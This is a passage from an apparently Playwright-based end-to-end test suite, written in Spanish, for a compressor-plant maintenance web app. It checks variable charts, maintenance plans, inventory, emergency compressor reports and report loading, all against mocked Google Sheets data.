      const tarjetasSub = [...c().querySelectorAll('.var-grupo[data-grupo="Subestación de cada compresor"] .var-grid > div')];
      const iSub = [...c().querySelectorAll('.var-grid > div')].indexOf(tarjetasSub[0]);
      out.seccion.sub = _variablesCharts[iSub].data.datasets[0].data.map(v => v === null ? '-' : v).join(',');
      out.seccion.subResumen = tarjetasSub[0].children[1].textContent.replace(/\s+/g, ' ').trim();
      out.seccion.subTitulo = tarjetasSub[0].firstElementChild.textContent.trim();
      const temp = await graficar('Temperaturas');
      out.temperaturas = temp.titulos.join(' | ');
      const vacio = await graficar('Bombas de vacío');
      out.vacio = { graficas: vacio.graficas, sinDatos: /sin datos/.test(vacio.resumen('En funcionamiento (de 14)')) };
      // Zipaquirá 1: sus 6 apartados y sus compresores, sin la entrega de la sala
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      abrirVariables('entregasala');
      out.zipa1 = {
        pestanas: [...document.querySelectorAll('#panel-variables .inv-subtab')].filter(x => x.offsetParent).map(x => x.dataset.vartab).join(','),
        abre: document.querySelector('#panel-variables .inv-subtab.active').dataset.vartab,
        equipos: document.querySelectorAll('#varEquipo-compresores option').length,
        grupos: document.querySelectorAll('#varEquipo-compresores optgroup').length,
      };
      const cat = _catalogoDeVariables();
      out.zipa1.catalogo = { sinEntrega: cat.every(f => f.hoja !== SH.entregaTurnoSala), conPdt: cat.some(f => f.columna === 'BPDTFiltroAire') };
      out.otraSede = _sedeConReportesTecnicos('montevideo') || _sedeConReportesTecnicos('valledupar');
      return out;
    });
    check('Variables Zipaquirá 2: un renglón en el menú y en el panel solo Compresores, Entrega de Turno, Secadores y Bombas de Vacío; un apartado que no tiene abre el primero; los compresores de su reporte por grupo, los IR incluidos',
      r.menu === 'Variables' && r.pestanas === 'compresores,entregasala,z2sec,z2vac' && r.abre === 'compresores'
      && r.gruposEquipo === 'Baja Presión:10 | Alta Presión:12' && r.conIR, r);
    check('Variables Zipaquirá 2: un compresor grafica las variables de su formato y, con reportes de antes, las del formato anterior que tienen datos (rotuladas); lecturas ordenadas por la hora en que se guardaron, sin las eliminadas',
      r.rc.graficas === 4 && r.rc.grupos === 'Presiones | Motor | Arrancador (Baja Presión) (formato anterior) | Sistema (Baja Presión) (formato anterior)'
      && r.rc.etiquetas === '01/10 8:05a.m.,01/10 3:20p.m.,01/10 6p.m.' && r.rc.presionNueva === ',,92' && r.rc.presionAnterior === '90,95,'
      && r.rc.lecturas && r.rc.sinPdt && r.rc.msg === '', r.rc);
    check('Variables Zipaquirá 2: el catálogo de variables del bot lleva las del formato nuevo',
      r.rc.catalogo === 'Z2PresionSistema,Z2PresionCarga,Z2Amperaje,Z2ValvulaEntrada,Z2ValvulaSalida,Z2TempAceite,Z2PresionAceite,Z2VibracionEtapa1,Z2VibracionEtapa2,Z2VibracionEtapa3,Z2TempEntradaAgua,Z2TempSalidaAgua,Z2TempCojineteAcople,Z2TempCojineteLibre,Z2HorasUso', r.rc.catalogo);
    check('Variables Zipaquirá 2: la entrega de turno se elige por parte (resumen y cada sección); sin entregas todavía lo dice sin error',
      r.etiquetaLista === 'Qué graficar'
      && r.opciones === 'Resumen del turno | Compresores de Baja Presión | Compresores de Alta Presión | Bombas de agua · Línea verde | Bombas de agua · Línea roja | Temperaturas | Bombas de vacío | Secadores de Alta Presión | Secadores de Baja Presión'
      && r.sinHoja === 'No hay entregas de turno en el rango de fechas elegido. | ', { opciones: r.opciones, sinHoja: r.sinHoja });
    check('Variables Zipaquirá 2: el resumen grafica las temperaturas y cuántos equipos de cada sección quedaron en servicio, turno a turno y sin las eliminadas ni las de fuera del rango',
      r2.resumen.graficas === 9 && r2.resumen.etiquetas === '01/10 6a.m.,01/10 2p.m.,01/10 10p.m.' && r2.resumen.lecturas
      && r2.resumen.sala === '30.5,31,32' && r2.resumen.ambiente === '14,16,12' && r2.resumen.baja === '6,7,5'
      && r2.resumen.verde === '2,-,-' && /sin datos/.test(r2.resumen.alta) && r2.resumen.grupos === 'Temperaturas | En servicio por sección', r2.resumen);
    check('Variables Zipaquirá 2: una sección grafica cuántos hay en cada estado, el estado de cada equipo como escalón (con el nombre de cada estado en el eje) y la subestación de cada compresor (en cuál quedó y cuántas veces cambió)',
      r2.seccion.graficas === 23 && r2.seccion.grupos === 'Cuántos en cada estado | Estado de cada equipo | Subestación de cada compresor'
      && r2.seccion.operando === '6,7,5' && r2.seccion.respaldo === '3,3,4' && r2.seccion.fuera === '1,0,1'
      && r2.seccion.estado === '3,3,3' && r2.seccion.eje === 'Fuera de servicio,Respaldo,Operando|after' && r2.seccion.ultimo === '1,2,1'
      && r2.seccion.sub === '1,-,3' && r2.seccion.subResumen === 'última: SUB 3 · 1 cambio' && r2.seccion.subTitulo === preparar.baja[0]
      && r2.temperaturas === 'Temperatura de sala [°C] | Temperatura ambiente [°C]' && r2.vacio.graficas === 17 && r2.vacio.sinDatos, r2.seccion);
    check('Variables: Zipaquirá 1 sigue con sus 6 apartados (más Bombas de Vacío y Vibraciones) y sus 7 compresores, el catálogo del bot no cambia y las demás sedes siguen sin Variables; sin errores de JS ni avisos',
      r2.zipa1.pestanas === 'compresores,secadores,emergencia,decorado,drycoolers,auxiliares,z1vac,z1vib,z1vdr,z1ter' && r2.zipa1.abre === 'compresores'
      && r2.zipa1.equipos === 7 && r2.zipa1.grupos === 0 && r2.zipa1.catalogo.sinEntrega && r2.zipa1.catalogo.conPdt && !r2.otraSede
      && errs.length === 0, { zipa1: r2.zipa1, otraSede: r2.otraSede, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Plan de Mantenimiento: cada sede ve sus propios compresores
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[],"replies":[]}' }) });
    const r = await p.evaluate(async () => {
      const espera = () => new Promise(x => setTimeout(x, 400));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true;
      const leer = async sede => {
        operacionActual = sede; abrirPlanMantenimiento(sede); await espera();
        const reg = document.getElementById('pmRegistroHorasContenido');
        const out = {
          equipos: [...reg.querySelectorAll('tbody td:first-child')].map(td => td.textContent.trim()),
          texto: reg.textContent,
        };
        pmMostrarSubTab('configinformes'); await espera();
        out.horaBase = document.querySelectorAll('#pmHoraBaseContenido .pm-hora-base').length;
        out.actividades = document.getElementById('pmActividadesContenido').innerText;
        return out;
      };
      return { zipa2: await leer('zipaquira2'), zipa1: await leer('zipaquira') };
    });
    const z2 = r.zipa2, z1 = r.zipa1;
    check('Plan de Mantenimiento de Zipaquirá 2: sus 22 compresores (Baja y Alta Presión) y sus 14 bombas de vacío en Registro y Configuración',
      z2.equipos.length === 36 && z2.equipos.includes('JOY 2') && z2.equipos.includes('IR 12') && !z2.equipos.includes('COMPRESOR DE EMERGENCIA NX200')
      && z2.equipos.filter(e => /^BOMBA DE VACIO /.test(e)).length === 14
      && !z2.equipos.some(e => /Secador/.test(e)) && /Baja Presión/.test(z2.texto) && /Alta Presión/.test(z2.texto) && /Bombas de Vacío/.test(z2.texto)
      && !/no captura horómetro/.test(z2.texto) && z2.horaBase === 36 && /todavía no están disponibles para esta sede/.test(z2.actividades) && errs.length === 0,
      { equipos: z2.equipos.length, horaBase: z2.horaBase, actividades: z2.actividades.slice(0, 80), errs: errs.slice(0, 2) });
    check('Plan de Mantenimiento de Zipaquirá: sigue con sus 11 compresores y el editor de actividades',
      z1.equipos.length === 11 && z1.equipos.includes('COMPRESOR DE EMERGENCIA NX200') && z1.horaBase === 11 && /Se aplica a/.test(z1.actividades),
      { equipos: z1.equipos.length, horaBase: z1.horaBase, actividades: z1.actividades.slice(0, 80) });
    await ctx.close();
  }
  {
    // Inventario de una sede nueva: la hoja solo tiene "Config". Abrirlo no
    // falla, y el primer producto crea la pestaña Productos.
    const pestanas = new Set(['Config']), creadas = [];
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': route => {
      const u = decodeURIComponent(route.request().url());
      const json = (status, cuerpo) => route.fulfill({ status, contentType: 'application/json', body: JSON.stringify(cuerpo) });
      if (/:batchUpdate/.test(u)) {
        const nueva = JSON.parse(route.request().postData()).requests[0]?.addSheet?.properties?.title;
        if (nueva) { pestanas.add(nueva); creadas.push(nueva); }
        return json(200, { replies: [] });
      }
      const rango = (u.match(/\/values\/([^?:]+)/) || [])[1] || '';
      if (rango && !pestanas.has(rango.split('!')[0])) return json(400, { error: { code: 400, message: 'Unable to parse range: ' + rango, status: 'INVALID_ARGUMENT' } });
      return json(200, { values: [], replies: [] });
    } });
    const r = await p.evaluate(async () => {
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira2'; operacionAutenticada = true;
      abrirInventario('zipaquira2');
      for (const sub of ['stock', 'lotes', 'servicios', 'proveedores', 'dashboard']) { invMostrarSubTab(sub); await new Promise(x => setTimeout(x, 300)); }
      const textoPanel = document.getElementById('panel-inventario').innerText;
      let stock = null, error = '';
      try {
        stock = (await obtenerStockInventarioDirecto('zipaquira2')).length;
        await registrarProductoInventarioDirecto('zipaquira2', { codigo: 'P-1', nombre: 'Filtro' });
      } catch (e) { error = e.message; }
      return { avisos, conError: /Unable to parse range|Error leyendo inventario/.test(textoPanel), stock, error };
    });
    check('Inventario de una sede nueva (hoja sin pestañas): abre vacío y el primer producto crea "Productos"',
      !r.conError && r.stock === 0 && !r.error && !r.avisos.some(a => /Unable to parse range|Error leyendo/.test(a)) && creadas.includes('Productos') && errs.length === 0,
      { ...r, creadas, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // B2: la fecha del reporte técnico sale de su franja y no se guarda antes de que abra
    const ctx = await b.newContext({ timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const p = await ctx.newPage();
    await p.clock.install({ time: new Date('2026-10-12T02:30:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    const r = await p.evaluate(() => ({
      abierta: _motivoReporteFueraDeVentana('2:00 a.m.'),
      antes: _motivoReporteFueraDeVentana('6:00 a.m.'),
      cerrada: _motivoReporteFueraDeVentana('10:00 p.m.'),
      fecha2am: _fechaDeFranjaReporte('2:00 a.m.'),
      fecha10pm: _fechaDeFranjaReporte('10:00 p.m.'),
      soloLectura: document.getElementById('rc_fecha').readOnly,
    }));
    check('B2: reporte técnico no se guarda antes de abrir ni después de cerrar', r.abierta === '' && /todavía no abre/.test(r.antes) && /ya pasó/.test(r.cerrada), r);
    check('B2: la fecha la pone la franja (2 a.m. de hoy, 10 p.m. de anoche)', r.fecha2am === '2026-10-12' && r.fecha10pm === '2026-10-11' && r.soloLectura, r);
    await ctx.close();
  }
  {
    // B6: con el almacenamiento bloqueado la app igual arranca; B7: "Salir" pide otra vez la clave de sede
    const ctx = await b.newContext();
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.addInitScript(() => {
      if (!location.search.includes('bloqueado')) return;
      for (const nombre of ['localStorage', 'sessionStorage']) {
        Object.defineProperty(window, nombre, { configurable: true, get() { throw new DOMException('bloqueado', 'SecurityError'); } });
      }
    });
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE + '?bloqueado', { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const login = await p.evaluate(() => !!document.getElementById('loginDocumento') && document.getElementById('loginDocumento').offsetParent !== null);
    check('B6: con el almacenamiento bloqueado la app arranca y muestra el login', errs.length === 0 && login, errs.slice(0, 2));

    await p.goto(BASE, { waitUntil: 'load' });
    // cerrarSesion recarga la página: se deja salir la llamada y se espera la recarga.
    await Promise.all([p.waitForEvent('load'), p.evaluate(() => { sessionStorage.setItem('operacionAutenticada', 'zipaquira'); setTimeout(() => cerrarSesion(), 50); })]);
    const tras = await p.evaluate(() => sessionStorage.getItem('operacionAutenticada'));
    await Promise.all([p.waitForEvent('load'), p.evaluate(() => { setTimeout(() => cerrarSesion(true), 50); })]);
    const trasSalir = await p.evaluate(() => sessionStorage.getItem('operacionAutenticada'));
    check('B7: "Salir" borra la sede validada; la sesión vencida no', tras === 'zipaquira' && trasSalir === null, { tras, trasSalir });

    // Un aviso seguido de una recarga ("Recargando...") se vuelve a mostrar al cargar
    await Promise.all([p.waitForEvent('load'), p.evaluate(() => { setTimeout(() => { alert('✅ Caché local limpiado. Recargando...'); location.reload(); }, 50); })]);
    await p.waitForTimeout(300);
    const avisoTrasRecarga = await p.evaluate(() => document.querySelector('#avisos .aviso.exito .aviso-texto')?.textContent || '');
    check('Avisos: el que va antes de una recarga se ve después de recargar', /Caché local limpiado/.test(avisoTrasRecarga), avisoTrasRecarga);

    await p.setViewportSize({ width: 390, height: 800 });
    const altoMapa = await p.evaluate(() => getComputedStyle(document.getElementById('mapaOperacion')).height);
    check('B13: el mapa de Inicio es más bajo en celular', altoMapa === '300px', altoMapa);
    await ctx.close();
  }
  {
    // Revisión general: fechas en hora de Colombia a las 8:30 p.m. (en UTC ya
    // es el día siguiente), la Hoja de Vida dentro de la pantalla, la barra
    // de abajo del celular, la pestaña "Actividades" solo en Zipaquirá y los
    // filtros con el estilo de la app.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota', viewport: { width: 1366, height: 900 } });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-15T20:30:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const invId = await p.evaluate(() => _invSpreadsheetId('zipaquira'));
    fake.crear(invId, 'Productos', [['Codigo', 'Nombre'], ['P-1', 'FILTRO']]);
    fake.crear(invId, 'Movimientos', [['Codigo', 'Fecha', 'Tipo', 'Cantidad'],
      ...['2026-10-14', '2026-10-15', '2026-10-16', '2026-10-17'].map((f, i) => ['P-1', f, 'INGRESO', String(i + 1)])]);
    const anchoHvd = () => p.evaluate(() => ({ pagina: document.documentElement.scrollWidth, ventana: innerWidth }));
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      const historial = await obtenerHistorialInventarioDirecto('zipaquira', { fechaDesde: '2026-10-15', fechaHasta: '2026-10-16' });
      abrirInventario('zipaquira'); await espera(300);
      const out = {
        historial: historial.map(m => m.fecha).sort().join(','),
        fechaMov: document.getElementById('invm_fecha').value,
        fechaServ: document.getElementById('invs_fecha').value,
      };
      // Borde, esquinas y fondo de la app (la letra puede ser propia: algunos filtros la llevan más pequeña).
      const muestra = document.body.appendChild(Object.assign(document.createElement('div'), { style: 'border:1px solid var(--border);border-radius:var(--radius);background:var(--surface)' }));
      const estilo = el => { const cs = getComputedStyle(el); return [cs.borderTopColor, cs.borderTopLeftRadius, cs.backgroundColor].join(' '); };
      const esperado = estilo(muestra); muestra.remove();
      const filtros = ['novBuscar', 'novFiltroMes', 'histSelectorVista', 'histBuscarEquipo', 'ieFiltroTipo', 'lotesBuscarProducto',
        'invsBuscar', 'provFiltroTipo', 'emph_filtro', 'empr_filtro', 'empb_pegar'];
      out.sinEstilo = filtros.filter(id => !document.getElementById(id) || estilo(document.getElementById(id)) !== esperado);
      // Las reglas propias siguen mandando: una celda de tabla de órdenes conserva su letra de 12px.
      document.querySelector('.dyn-table tbody')?.insertAdjacentHTML('beforeend', '<tr><td><input id="pruebaCelda"></td></tr>');
      out.celda = document.getElementById('pruebaCelda') ? getComputedStyle(document.getElementById('pruebaCelda')).fontSize : 'sin tabla';
      showPanel('historico'); document.getElementById('histSelectorVista').value = 'hvd'; histCambiarVista(); await espera(300);
      await hvdSeleccionarEquipo('CA1'); await espera(300);
      out.tablaRepuestos = !!document.querySelector('#hvdContenido .tabla-repuestos');
      return out;
    });
    const hvdPc = await anchoHvd();
    await p.setViewportSize({ width: 1024, height: 768 });
    const hvdTablet = await anchoHvd();
    await p.setViewportSize({ width: 390, height: 844 });
    const nav = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const activo = () => [...document.querySelectorAll('#bottomNav button.activo')].map(x => x.dataset.panel).join(',') || 'ninguno';
      const out = {};
      showPanel('cronograma'); await espera(200); out.reportes = activo();
      abrirInventario('zipaquira'); await espera(200); out.inventario = activo();
      showPanel('pendientes'); await espera(100); out.pendientes = activo();
      abrirPlanMantenimiento('zipaquira'); await espera(200); out.plan = activo();
      showPanel('novedades'); await espera(100);
      abrirVariables(VARIABLES_APARTADOS[0].key); await espera(200); out.variables = activo();
      operacionActual = 'zipaquira2';
      showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('actividades');
      out.subtabVieja = document.querySelector('#panel-cronograma .inv-subtab.active')?.dataset.crontab;
      return out;
    });
    check('Inventario: el historial filtrado por fechas trae los movimientos del día "Desde" y no los del día siguiente al "Hasta"',
      r.historial === '2026-10-15,2026-10-16', r.historial);
    check('Inventario: a las 8:30 p.m. la fecha de un movimiento o servicio nuevo es la de hoy, no la de mañana',
      r.fechaMov === '2026-10-15' && r.fechaServ === '2026-10-15', { mov: r.fechaMov, serv: r.fechaServ });
    check('Hoja de Vida: la ficha con su tabla de repuestos no se sale de la pantalla en computador ni en tablet',
      r.tablaRepuestos && hvdPc.pagina <= hvdPc.ventana && hvdTablet.pagina <= hvdTablet.ventana, { hvdPc, hvdTablet, tabla: r.tablaRepuestos });
    check('Filtros de Novedades, Histórico, Inventario y Empalme con el estilo de la app; las reglas propias siguen mandando',
      r.sinEstilo.length === 0 && r.celda === '12px', { sinEstilo: r.sinEstilo, celda: r.celda });
    check('Celular: la barra de abajo solo marca la sección en la que se está',
      nav.reportes === 'cronograma' && nav.pendientes === 'pendientes' && nav.inventario === 'ninguno' && nav.plan === 'ninguno' && nav.variables === 'ninguno', nav);
    check('Reportes: un enlace guardado a la pestaña que ya no está ("Actividades") abre las actividades del turno', nav.subtabVieja === 'temporal', nav);
    check('Revisión: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Reporte Emergencia: el Compresor IR tiene su propio formato (otro
    // controlador que el NXD 220). Se guarda a las 10:20 a.m., dentro de la
    // franja de las 10.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-15T10:20:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m)); window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'a@x' };
      showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('emergencia'); await espera(500);
      const elegir = async c => { const s = document.getElementById('re_compresor'); s.value = c; s.dispatchEvent(new Event('change')); await espera(50); };
      const etiquetas = () => [...document.querySelectorAll('#re_camposMediciones .field label')].map(l => l.textContent);
      const out = { sinElegir: document.getElementById('re_camposMediciones').textContent.trim() };
      await elegir('Compresor NXD 220');
      out.nxd = { campos: etiquetas().length, disP: etiquetas().some(t => /^Dis\. P/.test(t)), nivelVisible: document.getElementById('re_nivelAceiteWrap').style.display !== 'none',
        estados: [...document.querySelectorAll('#re_estadoEquipo option')].map(o => o.value).filter(Boolean).join(',') };
      await elegir('Compresor IR');
      out.ir = { campos: etiquetas(), nivelVisible: document.getElementById('re_nivelAceiteWrap').style.display !== 'none',
        etiquetaEstado: document.getElementById('re_estadoEquipoLabel').textContent,
        estados: [...document.querySelectorAll('#re_estadoEquipo option')].map(o => o.value).filter(Boolean).join(','),
        listas: document.querySelectorAll('#re_camposMediciones select').length };
      // Se llena el reporte del IR
      document.getElementById('re_tecnico').value = TECNICOS_REPORTE_EMERGENCIA[0];
      document.getElementById('re_hora').value = '10:00 a.m.';
      document.getElementById('re_estadoEquipo').value = 'Si';
      REPORTE_EMERGENCIA_CAMPOS_IR.forEach((c, i) => {
        const el = document.getElementById('re_' + c.id);
        el.value = c.tipo === 'opciones' ? 'OK' : c.tipo === 'texto' ? 'Automático' : String(100 + i);
      });
      document.getElementById('re_irHorasFuncionamiento').value = '15234.5';
      document.getElementById('re_irArranques').value = '';
      await guardarReporteEmergencia();
      out.faltaArranques = document.getElementById('re_msg').textContent;
      await elegir('Compresor IR');
      document.getElementById('re_tecnico').value = TECNICOS_REPORTE_EMERGENCIA[0];
      document.getElementById('re_hora').value = '10:00 a.m.';
      document.getElementById('re_estadoEquipo').value = 'Si';
      REPORTE_EMERGENCIA_CAMPOS_IR.forEach((c, i) => {
        document.getElementById('re_' + c.id).value = c.tipo === 'opciones' ? (c.col === 'IrEstadoFiltroEntrada' ? 'Alerta' : 'OK') : c.tipo === 'texto' ? 'Automático' : String(100 + i);
      });
      document.getElementById('re_irHorasFuncionamiento').value = '15234.5';
      await guardarReporteEmergencia();
      await espera(300);
      out.msg = document.getElementById('re_msg').textContent;
      const guardado = allReportesEmergencia[0] || {};
      out.vista = _construirHtmlReporteEmergencia(guardado);
      // Un reporte del IR de antes de su formato (con los campos del NXD) se sigue viendo completo.
      out.vistaVieja = _construirHtmlReporteEmergencia({ Codigo: 'RE-0000', Compresor: 'Compresor IR', Fecha: '2026-10-01', Hora: '6:00 a.m.',
        Tecnico: 'X', EstadoEquipo: 'Si', NivelAceite: 'Normal', DisP: '95', RunTime: '15000' });
      out.variables = VARIABLES_APARTADOS.find(a => a.key === 'emergencia').fuentes[0].campos('Compresor IR');
      out.variablesNxd = VARIABLES_APARTADOS.find(a => a.key === 'emergencia').fuentes[0].campos('Compresor NXD 220').length;
      out.avisos = avisos;
      return out;
    });
    const filas = fake.hoja(await p.evaluate(() => GOOGLE_CONFIG.spreadsheetId), 'ReporteEmergencia');
    const enc = filas[0] || [], fila = filas[1] || [];
    const val = col => fila[enc.indexOf(col)];
    const horas = fake.hoja(await p.evaluate(() => GOOGLE_CONFIG.spreadsheetId), 'HorasEquipos');
    const horasIr = (horas.find(f => f[0] === 'COMPRESOR EMERGENCIA IR160') || [])[1];
    check('Reporte Emergencia: el NXD 220 sigue con sus campos y nivel de aceite; los campos salen al elegir el compresor',
      /Elige el compresor/.test(r.sinElegir) && r.nxd.campos === 26 && r.nxd.disP && r.nxd.nivelVisible && r.nxd.estados === 'Si,No,En espera', { sinElegir: r.sinElegir, nxd: r.nxd });
    check('Compresor IR: su formato (configuración, horas, mediciones y mantenimiento), "¿en línea?" Sí/No y sin nivel de aceite',
      r.ir.campos.length === 24 && r.ir.campos[0] === 'Presión de carga [PSI]' && r.ir.campos.includes('Offset de esclavo [PSI]')
      && r.ir.campos.includes('Presión del cárter (tanque separador aire/aceite) [PSI]') && r.ir.campos.includes('Intervalo de servicios [h]')
      && !r.ir.campos.some(t => /^Dis\. P/.test(t)) && !r.ir.nivelVisible && /en línea/.test(r.ir.etiquetaEstado) && r.ir.estados === 'Si,No' && r.ir.listas === 3,
      { ir: r.ir });
    check('Compresor IR: no guarda con un campo vacío; guardado, sus horas de funcionamiento pasan al horómetro del IR160',
      /Arranques/.test(r.faltaArranques) && /guardado correctamente/.test(r.msg) && val('Compresor') === 'Compresor IR' && val('EstadoEquipo') === 'Si'
      && val('NivelAceite') === '' && val('RunTime') === '15234.5' && val('IrModoOperacion') === 'Automático' && val('IrEstadoFiltroEntrada') === 'Alerta'
      && val('IrPresionCarter') === '111' && val('DisP') === '' && horasIr === '15234.5',
      { falta: r.faltaArranques, msg: r.msg, RunTime: val('RunTime'), carter: val('IrPresionCarter'), filtro: val('IrEstadoFiltroEntrada'), horasIr });
    check('Compresor IR: la vista y el PDF muestran su formato (los reportes de antes, con el del NXD); Variables grafica sus campos (sin los de texto)',
      /¿Compresor en línea\?/.test(r.vista) && /Presión del cárter/.test(r.vista) && /Estado filtro de entrada/.test(r.vista) && !/Nivel de aceite/.test(r.vista)
      && r.variables.length === 32 && !r.variables.some(c => c.col === 'IrModoOperacion') && JSON.stringify(r.variables.find(c => c.col === 'IrEstadoSeparador').escala) === '["Requiere cambio","Alerta","OK"]'
      && r.variablesNxd === 37 && /Dis\. P/.test(r.vistaVieja) && /Nivel de aceite/.test(r.vistaVieja) && !/Presión del cárter/.test(r.vistaVieja),
      { variables: r.variables.length, nxd: r.variablesNxd, vistaVieja: /Dis\. P/.test(r.vistaVieja) });
    check('Compresor IR: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Reportes técnicos y capacidad: 60 días de reportes de compresores (42
    // por día) en una pestaña que, como las que crea la app, tiene sus 999
    // filas vacías al final.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-15T10:20:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const { id, invId, cols } = await p.evaluate(() => ({ id: GOOGLE_CONFIG.spreadsheetId, invId: _invSpreadsheetId('zipaquira'), cols: REPORTE_COMPRESORES_COLS }));
    const filas = [cols];
    let n = 0;
    for (let d = 59; d >= 0; d--) {
      const fecha = new Date(Date.UTC(2026, 9, 15 - d)).toISOString().slice(0, 10);
      for (let k = 0; k < 42; k++) {
        n++;
        filas.push(cols.map(c => ({ Codigo: `RC-${String(n).padStart(4, '0')}-P${n}`, Fecha: fecha, Hora: '6:00 a.m.', Tecnico: 'Técnico Uno',
          Compresor: 'Compresor de Alta Presión #1', Estado: 'Activo', FechaRegistro: fecha + 'T11:00:00Z' })[c] ?? '1'));
      }
    }
    fake.crear(id, 'ReporteCompresores', filas);
    fake.crear(invId, 'Config', [['clave-secreta']]);
    fake.crear(invId, 'Movimientos', [['Código', 'Fecha', 'Tipo'], ['P-1', '2026-07-01', 'INGRESO'], ['P-1', '2026-10-01', 'SALIDA']]);
    const lecturasCompletas = () => fake.peticiones.filter(x => /ReporteCompresores!A:ZZ/.test(x.ruta)).length;

    const abierto = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'a@x' };
      showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('compresores'); await espera(800);
      return { cargados: allReportesCompresores.length, siguiente: _siguienteCodigoReporteCompresor().slice(0, 7),
        masViejo: allReportesCompresores[allReportesCompresores.length - 1]?.Fecha };
    });
    const completasAlAbrir = lecturasCompletas();
    const viejos = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.confirmarAccion = async () => true;
      document.getElementById('rc_filtroDesde').value = '2026-08-17';
      document.getElementById('rc_filtroHasta').value = '2026-08-18';
      renderTablaReportesCompresores();
      const cargando = document.getElementById('rc_tablaWrap').textContent;
      await espera(800);
      const out = { cargando, filasTabla: document.querySelectorAll('#rc_tablaWrap tbody tr').length };
      const viejo = allReportesCompresores.find(f => f.Fecha === '2026-08-17');
      out.viejo = { codigo: viejo.Codigo, fila: viejo._row };
      await eliminarReporteCompresor(viejo.Codigo); await espera(500);
      out.trasEliminar = document.querySelectorAll('#rc_tablaWrap tbody tr').length;
      return out;
    });
    const hoja = fake.hoja(id, 'ReporteCompresores');
    const filaEliminada = hoja[viejos.viejo.fila - 1] || [];
    check('Reportes técnicos: al abrir se bajan los últimos días (no la historia entera) y el siguiente código sigue la numeración',
      completasAlAbrir === 0 && abierto.cargados > 300 && abierto.cargados < 700 && abierto.masViejo <= '2026-10-08' && abierto.siguiente === 'RC-2521',
      { completasAlAbrir, ...abierto });
    check('Reportes técnicos: fechas viejas en el filtro se traen al pedirlas; borrar uno viejo marca su fila correcta',
      /Cargando/.test(viejos.cargando) && viejos.filasTabla === 84 && filaEliminada[0] === viejos.viejo.codigo
      && filaEliminada[cols.indexOf('Estado')] === 'Eliminada' && viejos.trasEliminar === 83,
      { ...viejos, filaEliminada: filaEliminada[0] });

    // Capacidad de las hojas (admin): los tres archivos de la sede.
    const antesCapacidad = fake.peticiones.length;
    const cap = await p.evaluate(async () => {
      await abrirCapacidadHojas();
      const tarjetas = [...document.querySelectorAll('#capacidadOverlay .cap-archivo:not(#capArchivoAnual)')];
      return {
        tarjetas: tarjetas.map(t => t.querySelector('.cap-titulo')?.textContent),
        archivoAnualAlFinal: document.querySelector('#capacidadOverlay .cap-archivo:last-child')?.id === 'capArchivoAnual',
        operaciones: tarjetas[0]?.innerText || '',
        inventario: tarjetas[1]?.innerText || '',
